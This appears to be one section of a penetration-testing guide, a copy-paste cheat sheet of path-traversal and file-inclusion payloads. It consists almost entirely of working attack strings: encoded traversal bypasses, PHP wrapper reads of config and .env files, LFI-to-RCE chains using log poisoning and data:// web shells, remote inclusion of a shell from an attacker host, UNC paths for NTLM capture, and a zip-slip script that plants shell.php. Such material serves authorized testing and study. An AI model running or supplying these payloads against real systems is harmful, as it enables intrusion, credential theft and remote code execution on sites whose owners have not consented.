# Payloads & Cheat Sheet

Copy-paste library. Replace `‹…›`, keep reads non-destructive, use your own host for
RFI/OOB/UNC. Fuller technique context in `03`; bypass mechanics in `04`; wrappers/RCE in
`05`. `‹YOUR-HOST›` = your collaborator/listener; `‹FILE›` = target path.

---

## Traversal — Linux

```
../../../etc/passwd
../../../../../../../../../../etc/passwd                 # over-climb (depth-agnostic)
/etc/passwd                                              # absolute (no ../)
....//....//....//etc/passwd                             # non-recursive strip bypass
..././..././..././etc/passwd
..;/..;/..;/etc/passwd                                   # Tomcat/Spring segment drop
file:///etc/passwd                                       # explicit scheme
```

## Traversal — Windows

```
..\..\..\windows\win.ini
....\\....\\....\\windows\win.ini
C:\Windows\win.ini                                       # absolute
C:\inetpub\wwwroot\web.config::$DATA                     # NTFS ADS → source
..\PROGRA~1\..\windows\win.ini                           # 8.3 short name
\\‹YOUR-HOST›\share\x                                    # UNC (RCE + NTLM theft)
```

## Encoding ladder (apply to `../../../etc/passwd`)

```
..%2f..%2f..%2fetc%2fpasswd                              # slash URL-encoded
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd                  # dots+slash encoded
%252e%252e%252f%252e%252e%252fetc%252fpasswd            # double-encoded
%25%32%65%25%32%65%25%32%66                              # over-encoded → %2e%2e%2f
%c0%ae%c0%ae%c0%afetc%c0%afpasswd                        # overlong UTF-8
..%u2215..%u2215..%u2215windows%u2215win.ini            # IIS %u (16-bit)
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd      # fullwidth slash
..%5c..%5c..%5cwindows%5cwin.ini                         # encoded backslash
```

## Forced extension / prefix defeat

```
../../../etc/passwd%00                                   # null byte (legacy)
../../../etc/passwd%00.php
../../../etc/passwd/./././././././.                      # truncation padding
php://filter/convert.base64-encode/resource=/etc/passwd  # wrapper ends the path
/var/www/images/../../../../etc/passwd                   # satisfy base-dir prefix, then climb
```

## PHP wrappers — read / source disclosure

```
php://filter/convert.base64-encode/resource=config.php
php://filter/read=convert.base64-encode/resource=/var/www/html/.env
php://filter/convert.base64-encode/resource=file:///etc/passwd
php://filter/convert.iconv.UTF-8.UTF-16LE|convert.base64-encode/resource=‹FILE›
compress.zlib://file:///etc/passwd
zip:///var/www/uploads/a.zip%23inner.php
phar:///var/www/uploads/evil.jpg/x
glob:///var/www/html/*
```

## PHP LFI → RCE

```
# filter-chain → RCE (default ini, no file write):
python3 php_filter_chain_generator.py --chain '<?=`$_GET[0]`;?>'
?page=php://filter/‹GENERATED-CHAIN›/resource=php://temp&0=id

# data:// inline (needs allow_url_include=On):
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id
?page=data://text/plain,<?php system($_GET['c']);?>&c=id

# php://input (needs allow_url_include=On):
?page=php://input          [POST body] <?php system($_GET['c']); ?>

# expect:// (needs expect ext):
?page=expect://id

# log poisoning:
curl http://t/ -A '<?php system($_GET["c"]);?>'
?page=/var/log/apache2/access.log&c=id
ssh '<?php system($_GET["c"]);?>'@target ; ?page=/var/log/auth.log&c=id

# /proc:
curl 'http://t/?page=/proc/self/environ&c=id' -A '<?php system($_GET["c"]);?>'
?page=/proc/self/fd/7

# session / upload-progress:
?page=/var/lib/php/sessions/sess_‹PHPSESSID›&c=id
# multipart field PHP_SESSION_UPLOAD_PROGRESS = <?php system($_GET['c']);?>  (Cookie: PHPSESSID=x)

# CVE-2024-2961 trigger charset (full chain via ambionics/cnext-exploits):
convert.iconv.UTF-8.ISO-2022-CN-EXT
```

## RFI

```
?page=http://‹YOUR-HOST›/shell.txt&c=id          # shell.txt: <?php system($_GET['c']);?>
?page=ftp://‹YOUR-HOST›/shell.txt
?page=\\‹YOUR-HOST›\share\shell.php              # Windows UNC (no allow_url_include needed)
ssh2.exec://user:pass@‹HOST›:22/id
```

## Hosted RFI payload (on YOUR-HOST)

```php
<?php system($_GET['c']); ?>
```

## Zip-slip entry (archive filename, not the archive)

```python
import zipfile
z = zipfile.ZipFile('evil.zip','w')
z.writestr('../../../../var/www/html/shell.php', '<?php system($_GET["c"]);?>')
z.close()
```

## Quick one-liners

```bash
# fuzz a param with the SecLists LFI list, flag "root:" hits:
ffuf -u 'https://t/?page=FUZZ' -w /usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt \
     -mr 'root:.*:0:0:' -c

# curl a wrapper read and decode source:
curl -s 'https://t/?page=php://filter/convert.base64-encode/resource=config.php' | base64 -d

# capture NTLM from a Windows UNC include:
impacket-smbserver share ./srv -smb2support        # then fire ?page=\\you\share\x

# blind oracle file read:
python3 filters_chain_oracle_exploit.py --target 'https://t/?page=PLACEHOLDER' --file /etc/passwd --verb GET
```

## Base64 reference (so you recognise payloads in logs)

```
PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+   =  <?php system($_GET['c']);?>
```

> Full target-file list in `07`. Tooling and workflow in `10`.
